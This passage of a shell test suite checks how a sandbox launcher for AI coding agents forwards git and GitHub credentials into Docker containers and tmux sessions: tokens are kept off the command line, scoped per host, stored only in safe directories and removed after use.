    GH_TOKEN=tok XDG_RUNTIME_DIR="$TESTDIR/run" pane_launch '' --sandbox-git
    tmux_log_has "SANDBOX_TMUX_TOKENS=$run/agent-sandbox-git."
    container_env_has "SANDBOX_GIT_TOKEN=tok"
    # One that is not there, another user's say, is passed over.
    GH_TOKEN=tok XDG_RUNTIME_DIR="$TESTDIR/nowhere" pane_launch '' --sandbox-git
    tmux_log_has "SANDBOX_TMUX_TOKENS=$tmp/agent-sandbox-git."
    container_env_has "SANDBOX_GIT_TOKEN=tok"
    # And so is one where another user could put a file of theirs in its
    # place: one that others may write, without the sticky bit.
    local mode
    for mode in 777 770 702 720; do
        chmod "$mode" "$TESTDIR/run"
        GH_TOKEN=tok XDG_RUNTIME_DIR="$TESTDIR/run" pane_launch '' --sandbox-git
        tmux_log_has "SANDBOX_TMUX_TOKENS=$tmp/agent-sandbox-git."
        container_env_has "SANDBOX_GIT_TOKEN=tok"
    done
    for mode in 1777 755; do
        chmod "$mode" "$TESTDIR/run"
        GH_TOKEN=tok XDG_RUNTIME_DIR="$TESTDIR/run" pane_launch '' --sandbox-git
        tmux_log_has "SANDBOX_TMUX_TOKENS=$run/agent-sandbox-git."
    done
    # Or one that is in such a directory, and could be moved away whole, by a
    # link to it too.
    mkdir -p "$TESTDIR/open/run"
    chmod 700 "$TESTDIR/open/run"
    chmod 777 "$TESTDIR/open"
    ln -s "$TESTDIR/open/run" "$TESTDIR/link"
    local dir
    for dir in "$TESTDIR/open/run" "$TESTDIR/link"; do
        GH_TOKEN=tok XDG_RUNTIME_DIR="$dir" pane_launch '' --sandbox-git
        tmux_log_has "SANDBOX_TMUX_TOKENS=$tmp/agent-sandbox-git."
        container_env_has "SANDBOX_GIT_TOKEN=tok"
    done
    # A safe one is used by the name its links lead to: nobody can turn those
    # round in between.
    chmod 755 "$TESTDIR/open"
    GH_TOKEN=tok XDG_RUNTIME_DIR="$TESTDIR/link" pane_launch '' --sandbox-git
    tmux_log_has "SANDBOX_TMUX_TOKENS=$(cd "$TESTDIR/open/run" && pwd -P)/agent-sandbox-git."
}

@test "tmux: a token's file is not made in a directory that is another user's, the sticky bit or not" {
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    mkdir -p "$TESTDIR/theirs/run" "$TESTDIR/st"
    chmod 1777 "$TESTDIR/theirs"
    chmod 700 "$TESTDIR/theirs/run"
    own_tmpdir
    # Nobody but root can give a directory away: a stat that says so.
    local tmp theirs real
    tmp=$(cd "$TMPDIR" && pwd -P)
    theirs=$(cd "$TESTDIR/theirs" && pwd -P)
    real=$(command -v stat)
    cat > "$TESTDIR/st/stat" <<SH
#!/bin/sh
case "\$*" in *"%u $theirs") echo 54321; exit 0 ;; esac
exec "$real" "\$@"
SH
    chmod +x "$TESTDIR/st/stat"
    local dir
    for dir in "$theirs" "$theirs/run"; do
        GH_TOKEN=tok XDG_RUNTIME_DIR="$dir" PATH="$TESTDIR/st:$PATH" pane_launch '' --sandbox-git
        tmux_log_has "SANDBOX_TMUX_TOKENS=$tmp/agent-sandbox-git."
        # And without that stat it is taken, or this proves nothing.
        GH_TOKEN=tok XDG_RUNTIME_DIR="$dir" pane_launch '' --sandbox-git
        tmux_log_has "SANDBOX_TMUX_TOKENS=$dir/agent-sandbox-git."
    done
}

@test "tmux: a token that cannot be written in one directory goes in the next, and leaves nothing in the first" {
    [ -e /dev/full ] || skip "no /dev/full to fail a write with"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    mkdir -p "$TESTDIR/full" "$TESTDIR/mk"
    chmod 700 "$TESTDIR/full"
    own_tmpdir
    local full tmp real
    full=$(cd "$TESTDIR/full" && pwd -P)
    tmp=$(cd "$TMPDIR" && pwd -P)
    real=$(command -v mktemp)
    # A mktemp whose file in that directory takes no byte.
    cat > "$TESTDIR/mk/mktemp" <<SH
#!/bin/sh
case "\$1" in "$full"/*) ln -s /dev/full "$full/agent-sandbox-git.full" && echo "$full/agent-sandbox-git.full"; \${SHUT:+chmod 500 "$full"}; exit 0 ;; esac
exec "$real" "\$@"
SH
    chmod +x "$TESTDIR/mk/mktemp"
    GH_TOKEN=tok XDG_RUNTIME_DIR="$full" PATH="$TESTDIR/mk:$PATH" pane_launch '' --sandbox-git
    tmux_log_has "SANDBOX_TMUX_TOKENS=$tmp/agent-sandbox-git."
    container_env_has "SANDBOX_GIT_TOKEN=tok"
    [ -z "$(ls "$full")" ] || fail_with "left behind: $(ls "$full")"
    # Where that file cannot be taken away either, nothing goes on.
    [ "$(id -u)" -ne 0 ] || skip "root removes everything"
    rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"; : > "$FAKE_TMUX_LOG"
    GH_TOKEN=tok SHUT=1 XDG_RUNTIME_DIR="$full" PATH="$TESTDIR/mk:$PATH" run bash "$LAUNCH" --sandbox-git --sandbox-tmux-detached
    chmod 700 "$full"
    assert_failure
    assert_output_contains "cannot remove $full/agent-sandbox-git.full"
    refute_tmux_log 'new-session'
}

@test "tmux: no token is handed over to a launch that will not read one" {
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    GH_TOKEN=tok pane_launch ''
    refute_tmux_log 'TOKEN'
    container_env_lacks SANDBOX_GIT_TOKEN
    # The same word further on is the agent's.
    cd "$PROJECT"
    local words
    for words in '-p --sandbox-git' '--sandbox-ro --sandbox-git' '--sandbox-gpu --resume --sandbox-git'; do
        rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"; : > "$FAKE_TMUX_LOG"
        # shellcheck disable=SC2086  # words
        GH_TOKEN=tok FAKE_TMUX_SERVER_ENV='' run bash "$LAUNCH" --sandbox-tmux-detached $words
        assert_success
        tmux_log_has 'new-session'
        refute_tmux_log 'TOKEN'
    done
    GH_TOKEN=tok SANDBOX_NO_GIT=1 pane_launch '' --sandbox-git
    refute_tmux_log 'TOKEN'
    container_env_lacks SANDBOX_GIT_TOKEN
}

@test "tmux: a session that does not come to read its token leaves no file" {
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    mkdir -p "$TESTDIR/bad"
    own_tmpdir
    # tmux makes no session.
    printf '#!/bin/sh\ncase "$1" in new-session) exit 1 ;; has-session) exit 1 ;; esac\nexit 0\n' > "$TESTDIR/bad/tmux"
    chmod +x "$TESTDIR/bad/tmux"
    cd "$PROJECT"
    GH_TOKEN=tok PATH="$TESTDIR/bad:$PATH" run bash "$LAUNCH" --sandbox-git --sandbox-tmux-detached
    assert_failure
    assert_output_contains 'could not create the tmux session'
    [ -z "$(token_files)" ] || fail_with "left behind: $(token_files)"
    # The pane's launch is refused before it asks for a credential.
    printf 'GH_TOKEN=tok\0.\0' > "$TESTDIR/t/agent-sandbox-git.refused"
    SANDBOX_IN_TMUX=1 SANDBOX_TMUX_TOKENS="$TESTDIR/t/agent-sandbox-git.refused" SANDBOX_GPU=1 SANDBOX_NO_GPU=1 run bash "$LAUNCH"
    assert_failure
    assert_output_contains 'are both set'
    [ -z "$(token_files)" ] || fail_with "left behind: $(token_files)"
    # And the pane's own shell removes it when the launcher cannot start.
    local cmd
    local tmp; tmp=$(cd "$TMPDIR" && pwd -P)
    GH_TOKEN=tok pane_launch '' --sandbox-git
    printf 'GH_TOKEN=tok\0' > "$TESTDIR/t/agent-sandbox-git.left"
    cmd=$(sed -n 's/^tmux new-session .* \(SANDBOX_IN_TMUX=1 .*\)$/\1/p' "$FAKE_TMUX_LOG" \
        | sed -e "s#$tmp/agent-sandbox-git\.[A-Za-z0-9]*#$TESTDIR/t/agent-sandbox-git.left#g" -e "s#$LAUNCH#/nowhere/launcher#")
    case "$cmd" in *'/nowhere/launcher'*'agent-sandbox-git.left'*) ;; *) fail_with "the test did not find the pane's command: $cmd" ;; esac
    sh -c "$cmd" < /dev/null > /dev/null 2>&1 || true
    [ -z "$(token_files)" ] || fail_with "left behind: $(token_files)"
}

@test "tmux: a pane whose token is gone or cut short stops, and does not take another's" {
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=from-the-helper
    cd "$PROJECT"
    SANDBOX_IN_TMUX=1 SANDBOX_GIT=1 SANDBOX_TMUX_TOKENS="$TESTDIR/gone" run bash "$LAUNCH"
    assert_failure
    assert_output_contains 'could not be read: it is handed over once'
    refute_docker_ran 'docker run'
    # Nor one that is not whole: a full disk or a quota on a network
    # filesystem can say so only after the writing is over.
    local part
    for part in '' 'GH_TOK' 'GH_TOKEN=tok' 'GH_TOKEN=tok\0'; do
        # shellcheck disable=SC2059  # the \0 is printf's to read
        printf "$part" > "$TESTDIR/part"
        SANDBOX_IN_TMUX=1 SANDBOX_GIT=1 SANDBOX_TMUX_TOKENS="$TESTDIR/part" run bash "$LAUNCH"
        assert_failure
        assert_output_contains 'could not be read'
        [ ! -e "$TESTDIR/part" ] || fail_with "the file is still there"
    done
    refute_docker_ran 'docker run'
}

@test "tmux: a pane that cannot remove the file its token came in stops, and leaves no token in it" {
    [ "$(id -u)" -ne 0 ] || skip "root removes everything"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    mkdir -p "$TESTDIR/shut"
    printf 'GH_TOKEN=tok\0.\0' > "$TESTDIR/shut/file"
    chmod 500 "$TESTDIR/shut"
    cd "$PROJECT"
    SANDBOX_IN_TMUX=1 SANDBOX_GIT=1 SANDBOX_TMUX_TOKENS="$TESTDIR/shut/file" run bash "$LAUNCH"
    chmod 700 "$TESTDIR/shut"
    assert_failure
    assert_output_contains "cannot remove $TESTDIR/shut/file"
    refute_output_contains 'still in it'
    [ ! -s "$TESTDIR/shut/file" ] || fail_with "the token is still in the file"
    refute_docker_ran 'docker run'
}

@test "tmux: a token that no file can be written for stops the launch, and starts no session" {
    [ "$(id -u)" -ne 0 ] || skip "root writes everywhere"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    mkdir -p "$TESTDIR/no"
    printf '#!/bin/sh\nexit 1\n' > "$TESTDIR/no/mktemp"
    chmod +x "$TESTDIR/no/mktemp"
    cd "$PROJECT"
    GH_TOKEN=tok PATH="$TESTDIR/no:$PATH" run bash "$LAUNCH" --sandbox-git --sandbox-tmux-detached
    assert_failure
    assert_output_contains 'cannot hand your git token to the tmux session'
    refute_tmux_log 'new-session'
}

@test "tmux: a server started under SANDBOX_APPTAINER=1 does not loosen later sessions" {
    pane_launch 'SANDBOX_APPTAINER=1'
    refute_session_flag "--device=/dev/fuse" "claude-sandbox-testuser"
    argv_lacks "seccomp="
    argv_lacks "systempaths="
    pane_launch '' --sandbox-apptainer
    assert_session_flag "--device=/dev/fuse" "claude-sandbox-testuser"
}

@test "tmux: SANDBOX_NO_GIT=1 at launch withholds the git identity inside the pane too" {
    export FAKE_GIT_NAME='Ada Lovelace' FAKE_GIT_EMAIL=ada@example.com
    # Without it the identity goes in, so its absence below means something.
    pane_launch ''
    argv_has "GIT_CONFIG_VALUE_0=Ada Lovelace"
    rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"; : > "$FAKE_DOCKER_ARGV"
    cd "$PROJECT"
    SANDBOX_NO_GIT=1 FAKE_TMUX_SERVER_ENV='' run bash "$LAUNCH" --sandbox-tmux-detached
    assert_success
    assert_session_flag "--cap-drop=ALL" "claude-sandbox-testuser"
    argv_lacks "Ada Lovelace"
    argv_lacks "ada@example.com"
    # And the other way round: the server's own SANDBOX_NO_GIT is not this
    # launch's, which asked for nothing of the kind.
    pane_launch 'SANDBOX_NO_GIT=1'
    argv_has "GIT_CONFIG_VALUE_0=Ada Lovelace"
}

@test "tmux: SANDBOX_WORKDIR is this launch's, in both directions" {
    rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"; : > "$FAKE_DOCKER_ARGV"
    cd "$PROJECT"
    SANDBOX_WORKDIR=/workspace FAKE_TMUX_SERVER_ENV='' run bash "$LAUNCH" --sandbox-tmux-detached
    assert_success
    assert_session_flag "/workspace" "claude-sandbox-testuser"
    # A server started with it must not send every later project to
    # /workspace: that is one shared project identity for all of them.
    pane_launch 'SANDBOX_WORKDIR=/workspace'
    refute_session_flag "/workspace" "claude-sandbox-testuser"
    assert_session_flag "$(phys "$PROJECT")" "claude-sandbox-testuser"
}

@test "tmux: the GPU pair is this launch's, in both directions" {
    export SANDBOX_FAKE_NVIDIA_HOST=yes FAKE_DOCKER_GPUS="NVIDIA A100"
    # The server said no GPU; this launch said nothing, so the default applies.
    pane_launch 'SANDBOX_NO_GPU=1'
    assert_session_flag "--gpus" "claude-sandbox-testuser"
    # The server said GPU; this launch said no.
    pane_launch 'SANDBOX_GPU=1' --sandbox-no-gpu
    refute_session_flag "--gpus" "claude-sandbox-testuser"
}

@test "tmux: a server started under another profile does not log later sessions in as it" {
    pane_launch 'SANDBOX_PROFILE=work'
    argv_lacks "claude-profile-work"
    assert_session_flag "claude-config-testuser:/home/agent/.claude" "claude-sandbox-testuser"
}

@test "tmux: the docker daemon is the one this shell would use" {
    cd "$PROJECT"
    DOCKER_HOST=tcp://gpu-box:2376 DOCKER_CONTEXT=lab run bash "$LAUNCH" --sandbox-tmux
    assert_success
    tmux_log_has "DOCKER_HOST=tcp://gpu-box:2376 DOCKER_CONTEXT=lab DOCKER_CONFIG='' "
    # Unset here, they are emptied in the pane, whatever the server has.
    : > "$FAKE_TMUX_LOG"; rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"
    run bash "$LAUNCH" --sandbox-tmux
    assert_success
    tmux_log_has "DOCKER_HOST='' DOCKER_CONTEXT='' DOCKER_CONFIG='' "
}

@test "tmux: a value with spaces and quotes survives into the pane" {
    rm -rf "$FAKE_TMUX_STATE"; mkdir -p "$FAKE_TMUX_STATE"; : > "$FAKE_DOCKER_ARGV"
    mkdir -p "$TESTDIR/odd dir"
    cd "$PROJECT"
    SANDBOX_WORKDIR="/work space/it's" FAKE_TMUX_SERVER_ENV='' run bash "$LAUNCH" --sandbox-tmux-detached
    assert_success
    assert_session_flag "/work space/it's" "claude-sandbox-testuser"
}

@test "--sandbox-tmux without tmux installed says how to install it" {
    cd "$PROJECT"
    PATH="$(path_without tmux)" run bash "$LAUNCH" --sandbox-tmux
    assert_failure
    assert_output_contains 'tmux is not installed'
    assert_output_contains 'brew install tmux'
}

@test "--sandbox-tmux checks the image before creating a session" {
    rm -f "$FAKE_DOCKER_STATE/images/claude-sandbox-testuser.labels"
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-tmux
    assert_failure
    refute_tmux_log 'new-session'
}

# --- codex launcher --------------------------------------------------------

@test "the codex launcher rebuilds only when npm reports a new version" {
    bash "$(installer codex)" >/dev/null 2>&1
    cd "$PROJECT"
    : > "$FAKE_DOCKER_LOG"
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox"
    assert_success
    refute_docker_ran 'docker build'
    : > "$FAKE_DOCKER_LOG"
    FAKE_CODEX_VERSION=9.9.9 run bash "$HOME/.local/bin/codex-sandbox"
    assert_success
    assert_output_contains 'Codex 9.9.9 available'
    assert_docker_ran '--build-arg CODEX_VERSION=9.9.9'
    assert_docker_ran '--label sandbox.agent_uid='
}

@test "a codex rebuild at launch is on the images the last one was on, whatever their names stand for by now" {
    FAKE_CODEX_VERSION=1.2.3 bash "$(installer codex)" >/dev/null 2>&1
    cd "$PROJECT"
    export FAKE_DOCKER_DIGEST=sha256:2222
    local v
    # Twice: the second goes by what the first wrote down.
    for v in 9.9.8 9.9.9; do
        : > "$FAKE_DOCKER_LOG"
        FAKE_CODEX_VERSION=$v run bash "$HOME/.local/bin/codex-sandbox"
        assert_success
        assert_docker_ran '--build-context node:24-slim=docker-image://node:24-slim@sha256:1111 --build-context docker:29-cli=docker-image://docker:29-cli@sha256:3333'
        refute_docker_ran 'imagetools'
    done
    # An image from before that was written down: by the names.
    sed '/^sandbox.base_images=/d' "$FAKE_DOCKER_STATE/images/codex-sandbox-testuser.labels" > "$TESTDIR/l"
    mv "$TESTDIR/l" "$FAKE_DOCKER_STATE/images/codex-sandbox-testuser.labels"
    : > "$FAKE_DOCKER_LOG"
    FAKE_CODEX_VERSION=9.9.10 run bash "$HOME/.local/bin/codex-sandbox"
    assert_success
    assert_docker_ran 'docker build'
    refute_docker_ran '--build-context'
}

@test "the codex launcher survives an unreachable npm registry" {
    bash "$(installer codex)" >/dev/null 2>&1
    cd "$PROJECT"
    : > "$FAKE_DOCKER_LOG"
    FAKE_NPM_FAIL=1 run bash "$HOME/.local/bin/codex-sandbox"
    assert_success
    assert_output_contains 'npm version check failed'
    assert_docker_ran 'docker run'
}

@test "the codex launcher mounts only its own volume" {
    bash "$(installer codex)" >/dev/null 2>&1
    cd "$PROJECT"
    : > "$FAKE_DOCKER_ARGV"
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox"
    assert_success
    argv_has "codex-config-testuser:/home/agent/.codex"
    argv_has "codex"
    refute_output_contains 'claude'
}

# --- git identity and credentials ------------------------------------------
# All of these run against the fake git and gh in fixtures/fakebin, never the
# real ones: see the git pinning in common_setup for why that matters.

argv_lacks() {
    if grep -qF -- "$1" "$FAKE_DOCKER_ARGV"; then
        printf -- '--- argv ---\n%s\n' "$(cat "$FAKE_DOCKER_ARGV")" >&2
        fail_with "expected NO argument containing: $1"
    fi
    return 0
}

@test "the host git identity is passed through so the agent can commit" {
    cd "$PROJECT"
    export FAKE_GIT_NAME="Ada Lovelace" FAKE_GIT_EMAIL=ada@example.com
    run bash "$LAUNCH"
    assert_success
    argv_has "GIT_CONFIG_KEY_0=user.name"
    argv_has "GIT_CONFIG_VALUE_0=Ada Lovelace"
    argv_has "GIT_CONFIG_KEY_1=user.email"
    argv_has "GIT_CONFIG_VALUE_1=ada@example.com"
    argv_has "GIT_CONFIG_COUNT=2"
}

@test "an email but no name still yields a usable, correctly counted config" {
    cd "$PROJECT"
    export FAKE_GIT_EMAIL=ada@example.com
    run bash "$LAUNCH"
    assert_success
    argv_has "GIT_CONFIG_KEY_0=user.email"
    argv_has "GIT_CONFIG_COUNT=1"
}

@test "no git identity on the host means no git environment at all" {
    cd "$PROJECT"
    run bash "$LAUNCH"
    assert_success
    argv_lacks "GIT_CONFIG_COUNT"
    argv_lacks "GIT_CONFIG_KEY_0"
}

@test "a host without git launches normally rather than failing" {
    cd "$PROJECT"
    PATH="$(path_without git)" run bash "$LAUNCH"
    assert_success
    argv_has "--cap-drop=ALL"
    argv_lacks "GIT_CONFIG_COUNT"
}

@test "SANDBOX_NO_GIT suppresses identity and credentials entirely" {
    cd "$PROJECT"
    export FAKE_GIT_NAME="Ada Lovelace" FAKE_GIT_EMAIL=ada@example.com
    export SANDBOX_NO_GIT=1
    run bash "$LAUNCH"
    assert_success
    argv_lacks "GIT_CONFIG_COUNT"
}

@test "no credential is forwarded unless --sandbox-git is given" {
    cd "$PROJECT"
    export FAKE_GIT_NAME=Ada FAKE_GIT_EMAIL=ada@example.com
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH"
    assert_success
    argv_has "GIT_CONFIG_KEY_0=user.name"
    argv_lacks "SANDBOX_GIT_TOKEN"
    argv_lacks "s3cret"
    argv_lacks "credential."
}

@test "--sandbox-git forwards a credential scoped to the origin's host" {
    cd "$PROJECT"
    export FAKE_GIT_NAME=Ada FAKE_GIT_EMAIL=ada@example.com
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_USER=ada"
    container_env_has "SANDBOX_GIT_TOKEN=s3cret"
    argv_has "GIT_CONFIG_KEY_2=credential.https://github.com.helper"
    argv_has "GIT_CONFIG_COUNT=3"
    # The helper must name the container's variables, not expand them here.
    grep -qF 'SANDBOX_GIT_TOKEN"' "$FAKE_DOCKER_ARGV" \
        || fail_with "the credential helper did not reach the container intact"
}

@test "--sandbox-git never puts the token on docker's command line" {
    # The docker CLI stays attached for the whole session, and any user on the
    # host can read its argv with `ps` (/proc/PID/cmdline is world-readable).
    # So the token goes in docker's environment, readable only by its owner,
    # and the argv carries the bare names, which docker resolves from there.
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-git
    assert_success
    argv_lacks "s3cret"
    argv_lacks "SANDBOX_GIT_TOKEN="
    argv_lacks "SANDBOX_GIT_USER="
    argv_has "SANDBOX_GIT_TOKEN"
    argv_has "SANDBOX_GIT_USER"
    container_env_has "SANDBOX_GIT_TOKEN=s3cret"
}

@test "--sandbox-git strips the flag rather than passing it to the agent" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-git --dangerously-skip-permissions
    assert_success
    argv_has "--dangerously-skip-permissions"
    argv_lacks "--sandbox-git"
}

@test "--sandbox-git on an ssh remote says so instead of forwarding nothing quietly" {
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=git@github.com:ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-git
    assert_success
    assert_output_contains "no https remote"
    argv_lacks "SANDBOX_GIT_TOKEN"
}

@test "--sandbox-git with nothing in the credential store warns and still launches" {
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    run bash "$LAUNCH" --sandbox-git
    assert_success
    assert_output_contains "no credential stored"
    argv_lacks "SANDBOX_GIT_TOKEN"
    argv_has "--cap-drop=ALL"
}

@test "GH_TOKEN is preferred over the credential store for github.com" {
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=from-store
    export GH_TOKEN=from-env
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=from-env"
    argv_lacks "from-env"
    argv_lacks "from-store"
}

@test "gh supplies the token when the credential store has none" {
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GH_TOKEN=from-gh
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=from-gh"
    container_env_has "SANDBOX_GIT_USER=x-access-token"
    argv_lacks "from-gh"
}

@test "--sandbox-git logs in the image's gh with the same token, for github.com alone" {
    # gh asks no git credential helper: with the helper alone the agent could
    # push, and gh would say that nobody is logged in.
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "GH_TOKEN=s3cret"
    # By name only, as the other one.
    argv_has "GH_TOKEN"
    argv_lacks "GH_TOKEN="
    argv_lacks "s3cret"

    # Not without the flag, whatever the launching shell has.
    : > "$FAKE_DOCKER_ARGV"; : > "$FAKE_DOCKER_ENV"
    GH_TOKEN=the-shells run bash "$LAUNCH"
    assert_success
    argv_lacks "GH_TOKEN"
    container_env_lacks GH_TOKEN
}

@test "--sandbox-git gives gh nothing for a host that is not github.com" {
    # It may be GitHub Enterprise, where gh needs GH_HOST, which would break
    # it in a github.com clone; or it may be no GitHub at all. The shell's
    # own GH_TOKEN is github.com's, and does not come along.
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://ghe.corp.example/ada/looms.git
    export FAKE_GH_TOKEN=from-gh GH_TOKEN=the-shells
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=from-gh"
    argv_lacks "GH_TOKEN"
    argv_lacks "GH_HOST"
    argv_lacks "GH_ENTERPRISE_TOKEN"
    container_env_lacks GH_TOKEN
}

@test "a non-github https remote still gets its own scoped helper" {
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://gitlab.example.org/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-git
    assert_success
    argv_has "GIT_CONFIG_KEY_0=credential.https://gitlab.example.org.helper"
}

@test "userinfo in the remote URL does not confuse the host scoping" {
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN=https://ada@github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-git
    assert_success
    argv_has "GIT_CONFIG_KEY_0=credential.https://github.com.helper"
}

# --- --sandbox-git from a directory above several clones -------------------
# A directory holding several clones is not a repository, so it has no origin
# to read a host from, and --sandbox-git used to forward nothing there: the
# agent was handed every repository and could push from none. The hosts now
# come from the clones directly below, one credential per host.

@test "--sandbox-git above several clones forwards a credential for the host they share" {
    cd "$PROJECT"
    fake_clone engine https://github.com/ada/engine.git
    fake_clone looms https://github.com/ada/looms.git
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_USER=ada"
    container_env_has "SANDBOX_GIT_TOKEN=s3cret"
    argv_has "GIT_CONFIG_KEY_0=credential.https://github.com.helper"
    # One host, however many clones use it: one helper, one pair of variables.
    argv_has "GIT_CONFIG_COUNT=1"
    argv_lacks "SANDBOX_GIT_TOKEN_2"
    argv_lacks "s3cret"
    # Nobody typed this host, so the launcher has to say which one it found.
    assert_output_contains "forwarding a credential for github.com"
}

@test "--sandbox-git above clones of two hosts gives each host its own credential" {
    cd "$PROJECT"
    fake_clone engine https://gitlab.example.org/ada/engine.git
    fake_clone looms https://github.com/ada/looms.git
    export FAKE_GIT_CRED_STORE="$TESTDIR/creds"
    printf '%s\n' 'github.com ada gh-s3cret' 'gitlab.example.org lovelace gl-s3cret' \
        > "$FAKE_GIT_CRED_STORE"
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_USER=lovelace"
    container_env_has "SANDBOX_GIT_TOKEN=gl-s3cret"
    container_env_has "SANDBOX_GIT_USER_2=ada"
    container_env_has "SANDBOX_GIT_TOKEN_2=gh-s3cret"
    # gh is given github.com's, whichever of the two that is.
    container_env_has "GH_TOKEN=gh-s3cret"
    argv_has "GIT_CONFIG_KEY_0=credential.https://gitlab.example.org.helper"
    argv_has "GIT_CONFIG_KEY_1=credential.https://github.com.helper"
    argv_has "GIT_CONFIG_COUNT=2"
    # Each helper reads its own pair. Sharing one would hand github.com's
    # token to gitlab.example.org, or the other way round.
    argv_has 'GIT_CONFIG_VALUE_0=!f(){ test "$1" = get && printf "username=%s\npassword=%s\n" "$SANDBOX_GIT_USER" "$SANDBOX_GIT_TOKEN"; }; f'
    argv_has 'GIT_CONFIG_VALUE_1=!f(){ test "$1" = get && printf "username=%s\npassword=%s\n" "$SANDBOX_GIT_USER_2" "$SANDBOX_GIT_TOKEN_2"; }; f'
    # Still by name only, for every host.
    argv_lacks "s3cret"
    argv_lacks "SANDBOX_GIT_TOKEN="
    argv_lacks "SANDBOX_GIT_TOKEN_2="
    assert_output_contains "forwarding a credential for gitlab.example.org"
    assert_output_contains "forwarding a credential for github.com"
}

@test "--sandbox-git above clones names a host with nothing stored and forwards the rest" {
    cd "$PROJECT"
    fake_clone engine https://gitlab.example.org/ada/engine.git
    fake_clone looms https://github.com/ada/looms.git
    export FAKE_GIT_CRED_STORE="$TESTDIR/creds"
    printf '%s\n' 'github.com ada gh-s3cret' > "$FAKE_GIT_CRED_STORE"
    run bash "$LAUNCH" --sandbox-git
    assert_success
    assert_output_contains "no credential stored for gitlab.example.org"
    container_env_has "SANDBOX_GIT_TOKEN=gh-s3cret"
    argv_has "GIT_CONFIG_KEY_0=credential.https://github.com.helper"
    argv_has "GIT_CONFIG_COUNT=1"
    argv_lacks "gitlab.example.org"
    argv_lacks "SANDBOX_GIT_TOKEN_2"
}

@test "--sandbox-git above clones with no https remote says where it looked" {
    cd "$PROJECT"
    fake_clone looms git@github.com:ada/looms.git
    fake_clone scratch
    mkdir notes
    export FAKE_GIT_CRED_USER=ada FAKE_GIT_CRED_PASS=s3cret
    run bash "$LAUNCH" --sandbox-git
    assert_success
    assert_output_contains "no https remote here or in a repository directly below"
    argv_lacks "SANDBOX_GIT_TOKEN"
    argv_has "--cap-drop=ALL"
}

@test "a repository's own remote is never widened by the clones below it" {
    cd "$PROJECT"
    fake_clone vendored https://gitlab.example.org/ada/engine.git
    export FAKE_GIT_ORIGIN=https://github.com/ada/looms.git
    export FAKE_GIT_CRED_STORE="$TESTDIR/creds" FAKE_GIT_LOG="$TESTDIR/git.log"
    printf '%s\n' 'github.com ada gh-s3cret' 'gitlab.example.org lovelace gl-s3cret' \
        > "$FAKE_GIT_CRED_STORE"
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=gh-s3cret"
    argv_lacks "gitlab.example.org"
    argv_lacks "SANDBOX_GIT_TOKEN_2"
    refute_output_contains "forwarding a credential"
    if grep -qF -- ' -C ' "$FAKE_GIT_LOG"; then
        fail_with "the clones below a repository were consulted: $(cat "$FAKE_GIT_LOG")"
    fi

    # An ssh origin is still an origin: nothing to forward, and no going
    # looking for something else to forward instead.
    : > "$FAKE_DOCKER_ARGV"; : > "$FAKE_GIT_LOG"
    export FAKE_GIT_ORIGIN=git@github.com:ada/looms.git
    run bash "$LAUNCH" --sandbox-git
    assert_success
